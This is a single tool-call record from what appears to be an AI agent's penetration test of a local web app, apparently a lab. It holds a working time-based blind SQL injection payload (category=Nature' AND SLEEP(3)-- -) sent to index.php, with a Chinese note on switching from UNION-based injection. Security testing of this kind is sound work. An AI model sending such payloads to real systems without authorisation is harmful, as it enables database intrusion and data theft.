# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: UNION注入无回显，改用时间盲注验证注入点活性

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, 若响应延迟\u003e3s则确认时间盲注可行","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","query-params":"category=Nature' AND SLEEP(3)-- -","redirect-times":0,"show-request":"yes","timeout":15,"url":"http://127.0.0.1:32843/index.php"},"human_readable_thought":"UNION注入无回显，改用时间盲注验证注入点活性","identifier":"sqli_blind_time_verify","next_movements":[{"id":"sqli_category_detect","op":"doing"}]}
```

